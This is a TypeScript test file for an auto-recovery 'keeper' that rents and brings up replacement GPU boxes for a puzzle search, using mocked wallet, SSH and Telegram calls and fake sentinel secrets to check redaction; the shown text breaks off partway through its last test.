// SPDX-License-Identifier: AGPL-3.0-only
// Auto-recovery: the keeper (keeper.ts) against a mock Texel wallet in Texel's real shapes
// (texel-mock.ts) and a scripted box behind SSH; the endpoint file every command follows; the
// kept kernel; the day closed without its box; the owner's alerts. No call leaves the machine:
// Texel is a local port, SSH is a script, Telegram is an injected fetch.

import { test } from 'node:test';
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { spawnSync } from 'node:child_process';
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, rmSync, statSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { alert } from '../src/alerts.ts';
import { boostConfigFromEnv, boostPaths } from '../src/boost/boost.ts';
import { newBook, topUp, writeBook } from '../src/boost/leases.ts';
import { configFromEnv, pullOverSsh, runDay } from '../src/daily.ts';
import type { DailyConfig } from '../src/daily.ts';
import { dayDate, parseLedger } from '../src/daylog.ts';
import { keepKernel } from '../src/experiment.ts';
import { keeperConfigFromEnv, tick } from '../src/keeper.ts';
import type { KeeperConfig, KeeperDeps } from '../src/keeper.ts';
import { kernelNote, keptFile, keptOverlay, mainBoxFile, mainTarget, provisionSteps, pull, readMainBox, saveKept, setMainBox } from '../src/provision.ts';
import { KERNEL, PARAMS, isHeld, setHold } from '../src/runner.ts';
import type { Exec, Lab, LeaseQueue } from '../src/runner.ts';
import { TexelError, texel, waitForSsh } from '../src/texel.ts';
import { blockOrder, verifyDayLog } from '../src/verify.ts';
import { TEST_PUB, answer, fixture, insId, put, serve, wallet as newWallet } from './texel-mock.ts';
import type { Wallet } from './texel-mock.ts';

// Whatever the shell running the tests has set: never a real message, never a real Texel call.
for (const k of ['BOMBE_TELEGRAM_TOKEN', 'BOMBE_TELEGRAM_CHAT', 'TEXEL_KEY', 'BOMBE_GPU_HOST']) delete process.env[k];

const SEED = 'bombe-v1';
const KEY = 'txk_keeper_test_key_not_real';
const T0 = 1_800_000_000;
const order = blockOrder(SEED, 30);
const line = (step: number, unix = T0 - 86400 + step) =>
  JSON.stringify({
    puzzle: 71, seed: SEED, step, block: Number(order(BigInt(step))), block_bits: 40, keys: 2 ** 40, share_bits: 36, shares: [],
    started_unix: unix, seconds: 270, backend: 'cuda', engine: '0.1.0',
  }) + '\n';
const balance = (credits: number) => ({ ...fixture('credits.json'), balanceMicros: Math.round(credits * 1e6) });
const quiet = (t: { mock: { method: (o: object, m: string, f: () => void) => unknown } }) => {
  t.mock.method(console, 'log', () => {});
  t.mock.method(console, 'error', () => {});
};

/** A lab that only reads, as the experiment's lab answers after a promote. */
const labWith = (files: Record<string, string>): Lab => ({
  async read(p) {
    if (!(p in files)) throw new Error(`${p} does not exist yet`);
    return files[p];
  },
  status: async () => ({ hold: false, changed: false }),
  write: async () => {},
  run: async () => ({ ok: true, output: '' }),
  promote: async () => ({ ok: true, output: '' }),
});

// ---------------------------------------------------------------------------------------------
// One scripted box behind SSH: what provision.ts and pull() send to it, answered the way the box
// would (runner.ts's status, the ledger restore, the kept kernel, gpu-check's exit code).

interface Box {
  ledger: string;
  hold: boolean;
  down: boolean;
  gpuCheck: number;
  /** gpu-check fails and the box stops answering. */
  diesInGpuCheck?: boolean;
  /** A remote command that contains this fails. */
  failAt?: string;
  started: boolean;
  queue: LeaseQueue | null;
  files: Map<string, string | null>;
  calls: string[];
}

function scripted(b: Box): Exec {
  return async (cmd, args, o = {}) => {
    const ok = (stdout = '') => ({ code: 0, signal: null, timedOut: false, out: stdout, stdout });
    const no = (code: number, out: string) => ({ code, signal: null, timedOut: false, out, stdout: '' });
    if (cmd === 'sh') {
      b.calls.push(args[1].includes('tar -xzf - -C bombe/engine') ? 'upload engine' : 'upload runner');
      return b.down ? no(255, 'no route') : ok();
    }
    if (cmd === 'ssh-keygen') {
      b.calls.push(`forget ${args.join(' ')}`);
      return ok();
    }
    assert.equal(cmd, 'ssh');
    const c = args.at(-1)!.replace(/^export PATH=[^;]*; /, '');
    b.calls.push(c);
    if (b.down) return no(255, 'ssh: connect to host: No route to host');
    if (b.failAt && c.includes(b.failAt)) return no(1, `${b.failAt}: failed`);
    if (c.includes('scripts/gpu-check.sh')) {
      if (b.diesInGpuCheck) b.down = true;
      return b.gpuCheck === 0 ? ok('gpu-check: ok') : no(b.gpuCheck, b.gpuCheck === 42 ? 'MATCH' : 'selftest FAILED');
    }
    if (c.startsWith('cat bombe/state/ledger.jsonl')) return ok(b.ledger);
    if (c.includes('action status')) {
      const heartbeat = b.started ? { unix: T0, state: b.hold ? 'hold' : 'searching', pid: 7, restarts: 0, ledger_bytes: b.ledger.length } : null;
      return ok(JSON.stringify({ ok: true, hold: b.hold, changed: false, heartbeat }) + '\n');
    }
    if (c.startsWith('test -s bombe/state/ledger.jsonl')) {
      if (!b.ledger) b.ledger = String(o.input);
      return ok();
    }
    const kept = c.match(/^cat > 'bombe\/engine\/(.+)\.tmp' && mv /);
    if (kept) b.files.set(kept[1], String(o.input));
    const removed = c.match(/^rm -f 'bombe\/engine\/(.+)'$/);
    if (removed) b.files.set(removed[1], null);
    if (c.startsWith('cat > bombe/state/leases.json.tmp')) b.queue = JSON.parse(String(o.input));
    if (c.includes('runner.ts run')) b.started = true;
    return ok();
  };
}

function setup(o: { credits?: number; cap?: string | null; gpus?: string[]; wallet?: Partial<Wallet> } = {}) {
  const dir = mkdtempSync(join(tmpdir(), 'bombe-keeper-'));
  const state = join(dir, 'state');
  const engine = join(dir, 'engine');
  mkdirSync(join(engine, 'crates', 'bombe-cuda', 'kernels'), { recursive: true });
  writeFileSync(join(engine, KERNEL), 'kernel v1\n');
  mkdirSync(state, { recursive: true });
  // The main box ran steps 0..4 alone, and the pull kept them here.
  let ledger = '';
  for (let s = 0; s < 5; s++) ledger += line(s);
  writeFileSync(join(state, 'ledger.jsonl'), ledger);
  // Then it died: Texel shows it ended, and the endpoint file still names it.
  const wallet = newWallet({ credits: balance(o.credits ?? 100), ...o.wallet });
  put(wallet, 1, 'ended', 'rtx-5090');
  writeFileSync(mainBoxFile(state), JSON.stringify({ instance: insId(1), gpu: 'rtx-5090', host: 'old.test', port: 22, user: 'root', since: 1 }));
  const box: Box = { ledger: '', hold: false, down: false, gpuCheck: 0, started: false, queue: null, files: new Map(), calls: [] };
  const cfg: KeeperConfig = {
    puzzle: 71, seed: SEED, stateDir: state, gpus: o.gpus ?? ['rtx-5090', 'rtx-4090', 'rtx-3090'],
    dailyCap: o.cap === undefined ? '30' : o.cap, sshKey: join(dir, 'bombe_gpu'), engineDir: engine,
  };
  const sent: { url: string; body: { chat_id: string; text: string }; signal: boolean }[] = [];
  const fakeFetch = (async (url: string | URL | Request, init?: RequestInit) => {
    sent.push({ url: String(url), body: JSON.parse(String(init?.body)), signal: init?.signal instanceof AbortSignal });
    return new Response('{"ok":true}', { status: 200 });
  }) as typeof fetch;
  let clock = T0;
  return {
    dir, state, engine, cfg, wallet, box, sent, ledger,
    at: (t: number) => (clock = t),
    async start(env: NodeJS.ProcessEnv = {}) {
      const m = await serve(wallet);
      const deps: KeeperDeps = {
        now: () => clock,
        texel: () => texel({ key: KEY, base: m.base, retries: 0 }),
        waitForSsh: (t, id) => waitForSsh(t, id, { pollMs: 1 }),
        exec: scripted(box),
        publicKey: () => TEST_PUB,
        alerts: { env, fetch: fakeFetch },
      };
      return { deps, close: m.close };
    },
    alerts: () => (existsSync(join(state, 'alerts.log')) ? readFileSync(join(state, 'alerts.log'), 'utf8') : ''),
    done: () => rmSync(dir, { recursive: true, force: true }),
  };
}

const NEW_BOX = { host: '192.0.2.10', port: 40022, user: 'root' }; // fixtures/texel/instance-running.json
const at = (b: Box, fragment: string) => b.calls.findIndex((c) => c.includes(fragment));

// ---------------------------------------------------------------------------------------------
// The keeper.

test('keeper: a dead main box is replaced: gpu-check before any search, the kept kernel, the search on after the last ledger line', async (t) => {
  quiet(t);
  const s = setup();
  await saveKept(labWith({ [KERNEL]: 'kernel v7\n' }), s.state, '2026-12-01', s.engine);
  const { deps, close } = await s.start();
  try {
    assert.equal(await tick(s.cfg, deps), 'replaced');
    assert.deepEqual(s.wallet.created, [{ gpu: 'rtx-5090' }]);
    assert.deepEqual(s.wallet.terminated, []);
    // The kept kernel goes over the source; gpu-check builds, selftests and benches it; only then
    // does the runner start.
    const kernel = `bombe/engine/${KERNEL}.tmp`;
    assert.ok(at(s.box, 'upload engine') < at(s.box, kernel) && at(s.box, kernel) < at(s.box, 'scripts/gpu-check.sh'));
    assert.ok(at(s.box, 'scripts/gpu-check.sh') < at(s.box, 'test -s bombe/state/ledger.jsonl'));
    assert.ok(at(s.box, 'test -s bombe/state/ledger.jsonl') < at(s.box, 'runner.ts run'));
    // In the public order of the configured seed: another seed would start at step 0 of another order.
    assert.match(s.box.calls[at(s.box, 'runner.ts run')], /--seed 'bombe-v1' /);
    // The endpoint's old host key goes before the first SSH call: Texel may reuse an endpoint.
    const forget = at(s.box, 'forget -R [192.0.2.10]:40022 -f ');
    assert.ok(forget >= 0 && forget < at(s.box, 'mkdir -p bombe/engine'));
    assert.match(s.box.calls[forget], /bombe_known_hosts$/);
    assert.equal(s.box.files.get(KERNEL), 'kernel v7\n');
    assert.equal(s.box.files.get(PARAMS), null);
    // The box got the controller's ledger: like the engine (ledger.rs next_step) it resumes one
    // past the highest step, 5, and every step before it is there.
    assert.equal(s.box.ledger, s.ledger);
    const steps = parseLedger(s.box.ledger).map((l) => l.step);
    assert.deepEqual(steps, [0, 1, 2, 3, 4]);
    assert.equal(steps.reduce((m, x) => Math.max(m, x + 1), 0), 5);
    // Everything that reaches the box follows it now.
    assert.deepEqual(readMainBox(s.state), { instance: insId(2), gpu: 'rtx-5090', ...NEW_BOX, since: T0 });
    assert.match(s.alerts(), new RegExp(`replaced ${insId(2)}: the main box is back: ${insId(2)} \\(rtx-5090\\), at 192\\.0\\.2\\.10:40022, on the kernel kept 2026-12-01, going on after step 4\\.`));
    assert.doesNotMatch(s.alerts(), /fallback/);
    // The next tick finds it live and rents nothing.
    s.at(T0 + 300);
    assert.equal(await tick(s.cfg, deps), 'live');
    assert.equal(s.wallet.created.length, 1);
  } finally {
    await close();
    s.done();
  }
});

test('keeper: once leases are on, the replacement runs the main box\'s leases, the dead box\'s unfinished one first', async (t) => {
  quiet(t);
  const s = setup();
  const b = newBook({ puzzle: 71, seed: SEED, start: 5, end: 2 ** 30 });
  const before = topUp(b, 'main', new Set(), T0 - 3600);
  writeBook(boostPaths(s.state).book, b);
  // The dead box had finished 5..8 of its first lease.
  writeFileSync(join(s.state, 'ledger.jsonl'), s.ledger + [5, 6, 7, 8].map((x) => line(x)).join(''));
  const { deps, close } = await s.start();
  try {
    assert.equal(await tick(s.cfg, deps), 'replaced');
    assert.deepEqual(s.box.queue!.leases, before.leases);
    assert.ok(at(s.box, 'leases.json.tmp') > 0 && at(s.box, 'leases.json.tmp') < at(s.box, 'runner.ts run'));
    assert.match(s.alerts(), /on its step leases\./);
  } finally {
    await close();
    s.done();
  }
});

test('keeper: GPUs in order; a cap or credits short of 25 hours skip one, no card free moves on, and a fallback says so', async (t) => {
  quiet(t);
  const rate: Record<string, number> = { 'rtx-5090': 1.19, 'rtx-4090': 0.89, 'rtx-3090': 0.5 };
  const cases: { name: string; credits?: number; cap?: string; full?: string[]; want: string; created: string[]; why?: RegExp }[] = [
    { name: 'the cap is short of a 5090', cap: '23', want: 'replaced', created: ['rtx-4090'], why: /rtx-5090: a day at 1.19 credits an hour needs a daily spend cap of 29.75/ },
    { name: 'the credits are short of a 5090', credits: 25, want: 'replaced', created: ['rtx-4090'], why: /rtx-5090: 25 credits are under the 29.75 that 24 hours and one to spare need/ },
    { name: 'no 5090 is free', full: ['rtx-5090'], want: 'replaced', created: ['rtx-5090', 'rtx-4090'], why: /No RTX 5090 is free right now\. Nothing was charged/ },
    { name: 'no GPU fits the cap', cap: '12', want: 'failed', created: [], why: /no GPU could be rented: rtx-5090: .*; rtx-4090: .*; rtx-3090: a day at 0.5 credits an hour needs a daily spend cap of 12.5/ },
    { name: 'no card free at all', full: ['rtx-5090', 'rtx-4090', 'rtx-3090'], want: 'failed', created: ['rtx-5090', 'rtx-4090', 'rtx-3090'], why: /no GPU could be rented/ },
    { name: 'no cap configured', cap: '', want: 'failed', created: [], why: /set TEXEL_DAILY_CAP/ },
  ];
  for (const c of cases) {
    const s = setup({ credits: c.credits, cap: c.cap, wallet: { full: c.full } });
    const { deps, close } = await s.start();
    try {
      assert.equal(await tick(s.cfg, deps), c.want, c.name);
      assert.deepEqual(s.wallet.created.map((x) => (x as { gpu: string }).gpu), c.created, c.name);
      // Nothing was ever asked for whose 25 hours the cap or the credits do not cover.
      for (const g of c.created) {
        assert.ok(25 * rate[g] <= Number(c.cap ?? 30) && 25 * rate[g] <= (c.credits ?? 100), `${c.name}: ${g}`);
      }
      if (c.why) assert.match(s.alerts(), c.why, c.name);
      if (c.want === 'replaced' && c.created.at(-1) !== 'rtx-5090') assert.match(s.alerts(), /, a fallback \(.*; the site quotes the rtx-5090\)/, c.name);
      // A failed rent tells the owner once per outage, not every 5 minutes.
      if (c.want === 'failed') assert.match(s.alerts(), new RegExp(`rent ${insId(1)}: no main box is live`));
    } finally {
      await close();
      s.done();
    }
  }
});

test('keeper: a rent whose answer was lost is adopted, a 409 adopts what landed first, and a live box is never rented beside', async (t) => {
  quiet(t);
  // Texel's clock is the test's: only an instance this tick's rent made is adopted.
  for (const w of [{ dropCreate: true, clock: () => T0 }, { race: true, clock: () => T0 }] as Partial<Wallet>[]) {
    const s = setup({ wallet: w });
    const { deps, close } = await s.start();
    try {
      assert.equal(await tick(s.cfg, deps), 'replaced');
      assert.equal(s.wallet.created.length, 1);
      assert.equal([...s.wallet.instances.values()].filter((i) => i.status !== 'ended').length, 1);
      assert.equal(readMainBox(s.state)!.instance, insId(2));
      for (const n of [1, 2]) {
        s.at(T0 + 300 * n);
        assert.equal(await tick(s.cfg, deps), 'live');
      }
      assert.equal(s.wallet.created.length, 1);
    } finally {
      await close();
      s.done();
    }
  }
});

test('keeper: a live main box is never ended or replaced, answering or not; silence and low credits are told, once per 6 hours', async (t) => {
  quiet(t);
  const token = '123456789:sentinel-telegram-token-not-real';
  const s = setup({ credits: 50 });
  // Texel runs the main box (rented by hand: the endpoint file still names the old one), and it
  // does not answer: no heartbeat came for hours.
  put(s.wallet, 2, 'running', 'rtx-5090', T0 - 7200).runningAt = new Date((T0 - 7200) * 1000).toISOString();
  s.box.down = true;
  const { deps, close } = await s.start({ BOMBE_TELEGRAM_TOKEN: token, BOMBE_TELEGRAM_CHAT: '42' });
  try {
    for (const n of [0, 1, 2]) {
      s.at(T0 + 300 * n);
      assert.equal(await tick(s.cfg, deps), 'live');
    }
    assert.deepEqual([s.wallet.terminated, s.wallet.created], [[], []]);
    assert.deepEqual(s.box.calls, []);
    // Followed: the pull and the rest go where Texel says the box is.
    assert.deepEqual(readMainBox(s.state), { instance: insId(2), gpu: 'rtx-5090', ...NEW_BOX, since: T0 });
    // Told once each: 50 credits are under two days of a 5090 (57.12); the log has every tick.
    assert.deepEqual(s.sent.map((m) => m.body.text.split(':')[0]), [`Bombe unreachable ${insId(2)}`, 'Bombe credits']);
    assert.ok(s.sent.every((m) => m.body.chat_id === '42' && m.signal && m.url === `https://api.telegram.org/bot${token}/sendMessage`));
    assert.match(s.sent[0].body.text, /no heartbeat has come from it for 120 minutes\. The keeper never ends a live box/);
    assert.equal(s.alerts().split('\n').filter((l) => l.includes('unreachable')).length, 3);
    // A box that beats is not silent, and one that is starting is left to start.
    writeFileSync(join(s.state, 'heartbeat.json'), JSON.stringify({ unix: T0 + 500, state: 'searching' }));
    s.at(T0 + 900);
    const lines = s.alerts().length;
    assert.equal(await tick(s.cfg, deps), 'live');
    assert.doesNotMatch(s.alerts().slice(lines), /unreachable/);
    s.wallet.instances.get(insId(2))!.status = 'starting';
    assert.equal(await tick(s.cfg, deps), 'live');
    assert.deepEqual([s.wallet.terminated, s.wallet.created], [[], []]);
  } finally {
    await close();
    s.done();
  }
});

test('keeper: under HOLD nothing is rented, ended or brought up, only read; a tick in progress is left alone', async (t) => {
  quiet(t);
  const s = setup();
  setHold(s.state);
  const { deps, close } = await s.start();
  try {
    assert.equal(await tick(s.cfg, deps), 'hold');
    assert.deepEqual([s.wallet.calls, s.box.calls], [['GET /instances'], []]);
    assert.match(s.alerts(), /hold: HOLD is set \(state\/HOLD\): the keeper rents, ends and brings up nothing/);
    rmSync(join(s.state, 'HOLD'));
    writeFileSync(join(s.state, 'keeper.lock'), '');
    assert.equal(await tick(s.cfg, deps), 'busy');
    assert.deepEqual([s.wallet.calls, s.box.calls], [['GET /instances'], []]);
    assert.equal(existsSync(join(s.state, 'keeper.lock')), true);
  } finally {
    await close();
    s.done();
  }
});

test('keeper: a HOLD that lands during the tick (the boost box\'s sync can bring one) stops it before the rent and before the bring-up', async (t) => {
  quiet(t);
  // While the GPUs are priced: no rent.
  const a = setup();
  const one = await a.start();
  try {
    const real = one.deps.texel;
    one.deps.texel = () => {
      const c = real();
      return { ...c, gpus: async () => (setHold(a.state), c.gpus()) };
    };
    assert.equal(await tick(a.cfg, one.deps), 'hold');
    assert.deepEqual([a.wallet.created, a.wallet.terminated, a.box.calls], [[], [], []]);
  } finally {
    await one.close();
    a.done();
  }
  // While the rented box starts: nothing goes onto it, and it is not ended either.
  const b = setup();
  const two = await b.start();
  try {
    two.deps.waitForSsh = async (tx, id) => {
      const e = await waitForSsh(tx, id, { pollMs: 1 });
      setHold(b.state);
      return e;
    };
    assert.equal(await tick(b.cfg, two.deps), 'hold');
    assert.deepEqual([b.wallet.created.length, b.wallet.terminated, b.box.calls], [1, [], []]);
    assert.match(b.alerts(), new RegExp(`bring-up ${insId(1)}: HOLD came up while ${insId(2)} \\(rtx-5090\\) started: nothing was put on it`));
  } finally {
    await two.close();
    b.done();
  }
});

test('keeper: a find during bring-up keeps the box, as the main box; a failed bring-up ends only that box, once a last read shows no HOLD', async (t) => {
  quiet(t);
  const cases: { name: string; box: Partial<Box>; want: string; ended: boolean; follows: boolean; said: RegExp }[] = [
    { name: 'gpu-check exits 42', box: { gpuCheck: 42 }, want: 'hold', ended: false, follows: true, said: /hold: HOLD is set/ },
    { name: 'gpu-check fails, the box holds a find', box: { gpuCheck: 1, hold: true }, want: 'hold', ended: false, follows: true, said: /hold: HOLD is set/ },
    { name: 'gpu-check fails, the box reads clean', box: { gpuCheck: 1 }, want: 'failed', ended: true, follows: false, said: /bring-up .*failed to come up, and the keeper ended it: build and gpu-check failed \(exit 1\)/ },
    { name: 'gpu-check fails and the box goes silent', box: { gpuCheck: 1, diesInGpuCheck: true }, want: 'failed', ended: false, follows: true, said: /after the engine ran on it, and it cannot be read now .* It is left up, since it may hold a find/ },
    { name: 'Rust fails to install', box: { failAt: 'command -v cargo' }, want: 'failed', ended: true, follows: false, said: /install Rust if missing failed/ },
  ];
  for (const c of cases) {
    const s = setup();
    Object.assign(s.box, c.box);
    const { deps, close } = await s.start();
    try {
      assert.equal(await tick(s.cfg, deps), c.want, c.name);
      assert.deepEqual(s.wallet.terminated, c.ended ? [insId(2)] : [], c.name);
      assert.equal(readMainBox(s.state)!.instance, c.follows ? insId(2) : insId(1), c.name);
      assert.equal(s.box.started, false, c.name);
      assert.match(s.alerts(), c.said, c.name);
      // The engine never ran before gpu-check: such a box is ended without a read.
      if (c.box.failAt) assert.equal(at(s.box, 'action status'), -1, c.name);
      if (c.want === 'hold') {
        assert.equal(isHeld(s.state), true, c.name);
        // From here on the keeper only reads.
        const calls = s.wallet.calls.length;
        assert.equal(await tick(s.cfg, deps), 'hold', c.name);
        assert.ok(s.wallet.calls.slice(calls).every((x) => x.startsWith('GET ')), c.name);
      }
    } finally {
      await close();
      s.done();
    }
  }
});

test('keeper: never from step 0 or in another order, and never past a kept kernel it cannot lay over', async (t) => {
  quiet(t);
  const cases: [string, (s: ReturnType<typeof setup>) => void, RegExp][] = [
    ['no ledger', (s) => rmSync(join(s.state, 'ledger.jsonl')), /holds no block of puzzle #71 with seed "bombe-v1" to go on after \(ENOENT: [^)]*\), and the keeper never starts the search from step 0/],
    ['a ledger that does not parse', (s) => writeFileSync(join(s.state, 'ledger.jsonl'), `{bad\n${line(0)}`), /to go on after \(ledger line 1: .*\), and the keeper never starts/],
    ['an empty ledger', (s) => writeFileSync(join(s.state, 'ledger.jsonl'), ''), /never starts the search from step 0/],
    ['another seed', (s) => writeFileSync(join(s.state, 'ledger.jsonl'), line(0).replace(SEED, 'other')), /never starts the search from step 0/],
    ['a kept kernel that is not one', (s) => writeFileSync(keptFile(s.state), '{"format":"x"}'), /kept\.json is not a kept kernel/],
  ];
  for (const [name, edit, why] of cases) {
    const s = setup();
    edit(s);
    const { deps, close } = await s.start();
    try {
      assert.equal(await tick(s.cfg, deps), 'failed', name);
      assert.deepEqual([s.wallet.created, s.wallet.added, s.box.calls], [[], [], []], name);
      assert.match(s.alerts(), why, name);
    } finally {
      await close();
      s.done();
    }
  }
});

test('keeper: no key, no token and no Jupyter token in an alert, a log line or a state file', async (t) => {
  quiet(t);
  const env = { TEXEL_KEY: 'sentinel-texel-key-0123456789', BOMBE_TELEGRAM_TOKEN: '987654321:sentinel-telegram-token-abcdef', BOMBE_TELEGRAM_CHAT: '42' };
  const jupyter = 'jupyter-token-sentinel-not-real';
  const s = setup({ wallet: { token: jupyter } });
  const { deps, close } = await s.start(env);
  try {
    // A replacement, then a rent that fails with an error carrying every secret.
    assert.equal(await tick(s.cfg, deps), 'replaced');
    s.wallet.instances.get(insId(2))!.status = 'ended';
    const real = deps.texel;
    deps.texel = () => ({ ...real(), credits: async () => { throw new Error(`boom ${env.TEXEL_KEY} ${env.BOMBE_TELEGRAM_TOKEN} ${KEY} sk-ant-api03-sentinel`); } });
    s.at(T0 + 3600);
    assert.equal(await tick(s.cfg, deps), 'failed');
    assert.match(s.alerts(), /rent ins_.*: no main box is live, and none is rented: boom \[redacted\] \[redacted\] \[redacted\] \[redacted\]/);
    assert.equal(s.sent.length, 2);
    const files = (readdirSync(s.state, { recursive: true }) as string[]).map((f) => join(s.state, f)).filter((f) => statSync(f).isFile()).map((f) => readFileSync(f, 'utf8'));
    for (const text of [...files, JSON.stringify(s.sent.map((m) => m.body))]) {
      for (const secret of [env.TEXEL_KEY, env.BOMBE_TELEGRAM_TOKEN, KEY, 'sk-ant-api03-sentinel', jupyter]) assert.ok(!text.includes(secret), secret);
    }
  } finally {
    await close();
    s.done();
  }
});

test('keeper: a box it did not rent in this tick is never ended, and one live before the rent is never adopted', async (t) => {
  quiet(t);
  // A rent by hand lands while the keeper prices the GPUs: adopted and brought up, and when its
  // first step fails it is left up, since the keeper cannot know whether it ever searched.
  const a = setup();
  a.box.failAt = 'mkdir -p bombe/engine';
  const one = await a.start();
  try {
    const real = one.deps.texel;
    one.deps.texel = () => {
      const c = real();
      return { ...c, gpus: async () => (a.wallet.instances.has(insId(2)) || put(a.wallet, 2, 'starting', 'rtx-5090', T0 - 5), c.gpus()) };
    };
    assert.equal(await tick(a.cfg, one.deps), 'failed');
    assert.deepEqual([a.wallet.created, a.wallet.terminated], [[], []]);
    assert.match(a.alerts(), new RegExp(`bring-up ${insId(1)}: ${insId(2)} \\(rtx-5090\\) failed to come up .*cannot be sure it never searched and never ends it`));
  } finally {
    await one.close();
    a.done();
  }
  // The main box has searched for two hours, holds a find, does not answer, and the tick's first
  // list missed it. The endpoint file names the dead box (an older one) or this one.
  for (const named of [1, 2]) {
    const s = setup();
    put(s.wallet, 2, 'running', 'rtx-5090', T0 - 7200).runningAt = new Date((T0 - 7200) * 1000).toISOString();
    Object.assign(s.box, { down: true, hold: true });
    if (named === 2) setMainBox(s.state, { instance: insId(2), gpu: 'rtx-5090', ...NEW_BOX }, T0 - 7200);
    const { deps, close } = await s.start();
    try {
      const real = deps.texel;
      let first = true;
      deps.texel = () => {
        const c = real();
        return { ...c, instances: async () => (first ? ((first = false), (await c.instances()).filter((i) => i.status === 'ended')) : c.instances()) };
      };
      assert.equal(await tick(s.cfg, deps), 'failed', `file names ${named}`);
      // Never adopted, never brought up, never ended.
      assert.deepEqual([s.wallet.terminated, s.box.calls], [[], []], `file names ${named}`);
      if (named === 1) {
        // Texel's one-instance rule refuses the rent, and the box older than the rent is not taken.
        assert.equal(s.wallet.created.length, 1);
        assert.match(s.alerts(), /renting rtx-5090 failed: texel POST \/instances: 409/);
      } else {
        // The box the file names is asked about by its id: not ended, so nothing is even asked for.
        assert.deepEqual(s.wallet.created, []);
        assert.match(s.alerts(), new RegExp(`but ${insId(2)} \\(state/main-box\\.json\\) does not show as ended: nothing is rented beside it`));
      }
    } finally {
      await close();
      s.done();
    }
  }
});

test('keeper: a box brought up by hand that no live instance backs is the owner\'s: nothing is rented beside it or followed away from it', async (t) => {
  quiet(t);
  const s = setup();
  // `provision.ts up --host other.example --port 2222` wrote this, and that box searches.
  setMainBox(s.state, { instance: null, gpu: null, host: 'other.example', port: 2222, user: 'root' }, T0 - 600);
  const pinned = readMainBox(s.state);
  const { deps, close } = await s.start();
  try {
    assert.equal(await tick(s.cfg, deps), 'pinned');
    // A live instance of the wallet elsewhere: not followed either.
    put(s.wallet, 2, 'running', 'rtx-5090', T0);
    s.at(T0 + 300);
    assert.equal(await tick(s.cfg, deps), 'pinned');
    assert.deepEqual([s.wallet.created, s.wallet.terminated, s.box.calls], [[], [], []]);
    assert.deepEqual(readMainBox(s.state), pinned);
    assert.match(s.alerts(), new RegExp(`pinned: state/main-box\\.json names root@other\\.example:2222, a box brought up by hand .*\\(Texel shows ${insId(2)} live elsewhere\\)`));
    // Brought up by hand on that very instance: watched, and its instance written in.
    setMainBox(s.state, { instance: null, gpu: null, ...NEW_BOX }, T0 + 400);
    s.at(T0 + 600);
    assert.equal(await tick(s.cfg, deps), 'live');
    assert.equal(readMainBox(s.state)!.instance, insId(2));
  } finally {
    await close();
    s.done();
  }
});

test('keeper: a HOLD that lands during the bring-up stops it before its next step, and the box stays as the main box', async (t) => {
  quiet(t);
  const s = setup();
  const { deps, close } = await s.start();
  try {
    const box = deps.exec;
    deps.exec = async (cmd, args, o) => {
      // The boost's sync copies its box's HOLD here while the engine goes up.
      if (cmd === 'sh' && args[1].includes('tar -xzf - -C bombe/engine')) setHold(s.state);
      return box(cmd, args, o);
    };
    assert.equal(await tick(s.cfg, deps), 'hold');
    assert.deepEqual([at(s.box, 'upload runner'), at(s.box, 'scripts/gpu-check.sh'), s.box.started], [-1, -1, false]);
    assert.deepEqual(s.wallet.terminated, []);
    assert.equal(readMainBox(s.state)!.instance, insId(2));
    assert.doesNotMatch(s.alerts(), /replaced/);
  } finally {
    await close();
    s.done();
  }
});

test('keeper: under HOLD the credits are still read: the box with the find ends when they run out', async (t) => {
  quiet(t);
  const s = setup({ credits: 5 });
  put(s.wallet, 2, 'running', 'rtx-5090', T0).runningAt = new Date(T0 * 1000).toISOString();
  setHold(s.state);
  const { deps, close } = await s.start({ BOMBE_TELEGRAM_TOKEN: '111:keeper-test-token-not-real', BOMBE_TELEGRAM_CHAT: '1' });
  try {
    assert.equal(await tick(s.cfg, deps), 'hold');
    assert.ok(s.wallet.calls.every((c) => c.startsWith('GET ')));
    assert.deepEqual(s.sent.map((m) => m.body.text.split(':')[0]), ['Bombe hold', 'Bombe credits']);
    assert.match(s.alerts(), /credits: 5 credits left on the main wallet: under two days of rtx-5090 .* Under HOLD the find may be on its disk: top the wallet up now/);
  } finally {
    await close();
    s.done();
  }
});

test('keeper: the lock of a tick that was killed is taken over at once; a running tick\'s is left alone', async (t) => {
  quiet(t);
  const s = setup();
  const lock = join(s.state, 'keeper.lock');
  const { deps, close } = await s.start();
  try {
    writeFileSync(lock, `${process.pid}\n`);
    assert.equal(await tick(s.cfg, deps), 'busy');
    // The controller restarted mid-tick: the pid in the lock runs no more.
    writeFileSync(lock, `${spawnSync(process.execPath, ['-e', '']).pid}\n`);
    assert.equal(await tick(s.cfg, deps), 'replaced');
    assert.equal(existsSync(lock), false);
  } finally {
    await close();
    s.done();
  }
});

test('keeper: a list that cannot be read, or no key to ask with, decides nothing, and the owner is told', async (t) => {
  quiet(t);
  const s = setup();
  put(s.wallet, 2, 'running', 'rtx-5090', T0 - 7200);
  s.box.gpuCheck = 1;
  const { deps, close } = await s.start();
  try {
    const real = deps.texel;
    let n = 0;
    deps.texel = () => {
      const c = real();
      return { ...c, instances: async () => (n++ === 0 ? Promise.reject(new TexelError('texel GET /instances: 502 (no answer)', 502)) : c.instances()) };
    };
    assert.equal(await tick(s.cfg, deps), 'error');
    assert.ok(s.wallet.calls.every((c) => !c.startsWith('POST')));
    assert.deepEqual(s.box.calls, []);
    assert.match(s.alerts(), /texel: Texel's list of instances could not be read, so the keeper decided nothing: texel GET \/instances: 502/);
    deps.texel = () => {
      throw new Error('TEXEL_KEY is not set');
    };
    s.at(T0 + 300);
    assert.equal(await tick(s.cfg, deps), 'error');
    assert.match(s.alerts(), /decided nothing: TEXEL_KEY is not set/);
  } finally {
    await close();
    s.done();
  }
});

test('keeper: a rent whose answer was lost, and the list after it too, is brought up by the next tick, not left idle', async (t) => {
  quiet(t);
  const s = setup({ wallet: { dropCreate: true, clock: () => T0 } });
  const { deps, close } = await s.start();
  try {
    const real = deps.texel;
    let flapping = true;
    deps.texel = () => {
      const c = real();
      let posted = false;
      return {
        ...c,
        createInstance: async (spec) => ((posted = true), c.createInstance(spec)),
        instances: async () => (posted && flapping ? Promise.reject(new TexelError('texel GET /instances: fetch failed', 0)) : c.instances()),
      };
    };
    assert.equal(await tick(s.cfg, deps), 'failed');
    assert.match(s.alerts(), /whether Texel rented anyway could not be read .* so the next tick looks again/);
    flapping = false;
